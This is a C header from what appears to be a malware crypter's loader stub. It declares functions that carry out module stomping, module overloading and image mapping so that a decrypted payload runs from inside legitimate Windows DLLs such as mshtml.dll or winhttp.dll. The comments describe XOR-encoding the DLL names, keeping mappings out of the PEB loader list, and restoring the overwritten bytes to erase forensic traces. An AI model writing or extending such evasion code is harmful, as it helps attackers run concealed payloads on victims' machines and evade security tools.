#ifndef MODULE_STOMPING_H
#define MODULE_STOMPING_H

#include <Windows.h>

#ifdef __cplusplus
extern "C" {
#endif

/* 11-DLL pool shared between Builder and Stub.
 * Builder picks 3 indices (via --preset or RANDOM) and stores them in .rsrc.
 * Stub decodes names at runtime via the internal DecodeDllName() helper
 * (XOR-encoded — no plaintext DLL names in .rdata).
 *
 * Index | DLL               | Group
 * ------+-------------------+----------
 *   0   | xpsservices.dll   | PRINT
 *   1   | msi.dll           | PRINT
 *   2   | dbghelp.dll       | PRINT
 *   3   | winmm.dll         | MEDIA
 *   4   | dxgi.dll          | MEDIA
 *   5   | oleaut32.dll      | MEDIA
 *   6   | winhttp.dll       | NETWORK
 *   7   | wtsapi32.dll      | NETWORK
 *   8   | wlanapi.dll       | NETWORK
 *   9   | bcrypt.dll        | CRYPTO
 *  10   | mshtml.dll        | WEB    (~17 MB .text — fits payloads > 2.5 MB)
 */

/*
 * Allocate memory via Module Stomping.
 * Iterates up to three DLLs identified by dll_indices (indices into the
 * XOR-encoded DLL table), stopping at the first usable host, and overwrites
 * dwRequired bytes at the site chosen by
 * FindStompSite(): the
 * largest non-chained RUNTIME_FUNCTION in the host's .pdata that fits, i.e. a
 * single function body — not a whole section.  Fallback: first executable
 * section at offset 0.
 * Returns RW memory backed by a legitimate file on disk, or NULL on failure.
 *
 *  dwRequired        — number of bytes needed (mutated decryptor size)
 *  dll_indices       — 3-byte array of indices into the XOR-encoded DLL table
 *  ppOriginalBytes   — [out] NtAllocateVirtualMemory'd buffer holding the original bytes
 *                      saved before stomping; the caller MUST restore and free this
 *                      after the payload is wiped.  NULL on failure to save.
 *  pOriginalBytesSz  — [out] size of ppOriginalBytes (== dwRequired on success)
 *
 * After the payload is done, the caller should:
 *   1. memcpy(execBuf, *ppOriginalBytes, *pOriginalBytesSz)  — write originals back
 *   2. NtProtect(execBuf, PAGE_EXECUTE_READ)                 — restore execute bit
 *   3. NtFreeVirtualMemory(*ppOriginalBytes, ...)             - release save buffer
 * This prevents DEP violations when other DLLs call into the stomped region,
 * and removes the forensic artifact of a zeroed .text section in memory.
 *
 * NOTE: execBuf is function-aligned, NOT page-aligned.  NtProtectVirtualMemory
 * rounds the base down and writes it back through the pointer, so every call
 * must use a separate PVOID variable — never &execBuf, or the decryptor call
 * target silently moves to the page base.
 */
PVOID ModuleStomp_Alloc(SIZE_T dwRequired, const BYTE dll_indices[3],
                        PVOID* ppOriginalBytes, SIZE_T* pOriginalBytesSz);

/*
 * Allocate memory via Module Overloading (NtCreateSection + NtMapViewOfSection).
 *
 * Maps a fresh, disk-backed copy of a pool DLL into the process WITHOUT going
 * through LoadLibraryW, so it never appears in PEB LDR.  VirtualQuery shows the
 * DLL file as the backing object (Type = MEM_IMAGE). It is not anonymous in
 * VAD terms, but it is absent from PEB LDR, so a VAD-to-LDR comparison exposes it.
 *
 * The write target is located by FindStompSite() (largest non-chained .pdata
 * function that fits dwRequired, else the first executable section at offset 0)
 * and made PAGE_READWRITE via NtProtect before
 * returning, using the same copy-on-write mechanism as stomping.
 * Original bytes are saved identically so Stub.cpp can use the same restore path.
 *
 *  dwRequired        — number of bytes needed (mutated decryptor size)
 *  ppOriginalBytes   — [out] save buffer for the original bytes (NtAllocateVirtualMemory'd)
 *  pOriginalBytesSz  — [out] size of save buffer (== dwRequired on success)
 *  ppViewBase        — [out] base of the NtMapViewOfSection mapping; caller MUST call
 *                      NtUnmapViewOfSection(-1, *ppViewBase) after restore to discard
 *                      the private copy-on-write pages.
 *
 * Caller cleanup (in Stub.cpp):
 *   1. memcpy(*ppOriginalBytes → execBuf)  — write originals back
 *   2. NtProtect(execBuf, PAGE_EXECUTE_READ)   ← via a separate PVOID, execBuf is
 *                                                function-aligned, not page-aligned
 *   3. NtFreeVirtualMemory(*ppOriginalBytes)
 *   4. NtUnmapViewOfSection(-1, *ppViewBase)  ← removes COW private pages
 */
PVOID ModuleOverload_Alloc(SIZE_T dwRequired, const BYTE dll_indices[3],
                           PVOID* ppOriginalBytes, SIZE_T* pOriginalBytesSz,
                           PVOID* ppViewBase);

/*
 * Map a pool DLL image with NtCreateSection(SEC_IMAGE) and make the first
 * dwImageSize bytes writable, so the caller can copy the payload image into
 * the view. The payload then runs from MEM_IMAGE backed by a system DLL
 * instead of a private allocation. Tries the three preset indices first,
 * then the whole pool. Returns the view base, or NULL when no host fits.
 * The mapping is NOT in PEB LDR (DllMain is not called).
 */
PVOID ModuleImage_Map(SIZE_T dwImageSize, const BYTE dll_indices[3], PVOID* ppViewBase);

#ifdef __cplusplus
}
#endif

#endif // MODULE_STOMPING_H
